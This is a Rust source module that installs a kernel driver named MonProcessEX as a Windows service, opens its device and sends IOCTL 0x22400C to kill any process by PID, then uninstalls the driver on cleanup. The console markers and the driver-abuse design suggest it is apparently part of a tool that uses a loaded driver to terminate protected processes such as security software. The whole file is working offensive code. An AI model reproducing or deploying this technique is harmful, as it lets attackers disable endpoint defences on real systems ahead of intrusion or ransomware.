use std::{io, ptr};
use std::ffi::c_void;
use std::path::Path;
use windows_sys::Win32::Foundation::{CloseHandle, HANDLE, INVALID_HANDLE_VALUE};
use windows_sys::Win32::Storage::FileSystem::{CreateFileW, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_NONE, OPEN_EXISTING};
use windows_sys::Win32::System::IO::DeviceIoControl;
use crate::ioctl::{IoctlDriverConfig, IoctlDriverManager};
use crate::utils::StartType;

pub struct MonProcessEX {
    manager: IoctlDriverManager,
    uninstalled: bool,
    h_device:HANDLE,
}

const IOCTL_KILL_PROCESS: u32 = 0x22400C;
impl MonProcessEX {
    pub fn new(driver_path: impl AsRef<Path>) -> io::Result<Self> {
        let path = driver_path.as_ref();
        if !path.exists() {
            return Err(io::Error::new(
                io::ErrorKind::NotFound,
                format!("Driver file not found: {:?}", path),
            ));
        }

        let config = IoctlDriverConfig::new("MonProcessEX", path)
            .with_display_name("MonProcessEX")
            .with_start_type(StartType::Demand);

        let manager = IoctlDriverManager::new(config);

        match manager.install(){
            Ok(_) => println!("[+] Service installed"),
            Err(e) => {
                if e.raw_os_error() != Some(1073) {
                    return Err(e);
                }
                println!("[*] Service already exists, reusing...");
            }
        }

        match manager.start() {
            Ok(_) => println!("[+] Service started"),
            Err(e) => {
                if e.raw_os_error() != Some(1056) {
                    let _ = manager.uninstall();
                    return Err(e);
                }
                println!("[*] Service already running...");
            }
        }
        
        let device_path: Vec<u16> = "\\\\.\\MonProcessEX\0".encode_utf16().collect();

        let h_device = unsafe {
            CreateFileW(device_path.as_ptr(),
                        0x80000000 | 0x40000000, // GENERIC_READ | GENERIC_WRITE
                        FILE_SHARE_NONE,
                        ptr::null(),
                        OPEN_EXISTING,
                        FILE_ATTRIBUTE_NORMAL,
                        ptr::null_mut() as HANDLE,)
        };
        if h_device == INVALID_HANDLE_VALUE {
            let err = io::Error::last_os_error();
            println!("[-] Failed to open device. Error: {}", err);
            return Err(err);
        }

        println!("[+] MonProcessEX installed and started");
        Ok(Self {
            manager,
            uninstalled: false,
            h_device,
        })
    }

    fn close_handle(&mut self) {
        if !self.h_device.is_null() && self.h_device != INVALID_HANDLE_VALUE {
            unsafe {
                CloseHandle(self.h_device);
            }
            self.h_device = INVALID_HANDLE_VALUE;
        }
    }

    pub fn uninstall(&mut self) -> io::Result<()> {
        if self.uninstalled {
            return Ok(());
        }

        self.close_handle();

        let _ = self.manager.stop();

        self.manager.uninstall()?;
        self.uninstalled = true;
        Ok(())
    }

    pub fn kill_process(&self, target_pid: u32) -> io::Result<()> {
        unsafe {
            let mut bytes_returned: u32 = 0;
            let ok = DeviceIoControl(
                self.h_device,
                IOCTL_KILL_PROCESS,
                &target_pid as *const u32 as *const c_void,
                size_of::<u32>() as u32,
                ptr::null_mut(),
                0,
                &mut bytes_returned,
                ptr::null_mut(),
            );
            if ok == 0 {
                let err = io::Error::last_os_error();
                println!("[-] Failed to kill process. Error: {}", err);
                return Err(err);
            }

            Ok(())
        }
    }

}

impl Drop for MonProcessEX {
    fn drop(&mut self) {

        if !self.uninstalled {
            if let Err(e) = self.uninstall() {
                eprintln!("[!] Warning: failed to uninstall MonProcessEX: {}", e);
            } else {
                println!("[*] MonProcessEX uninstalled automatically");
            }
        }

        self.close_handle();
    }
}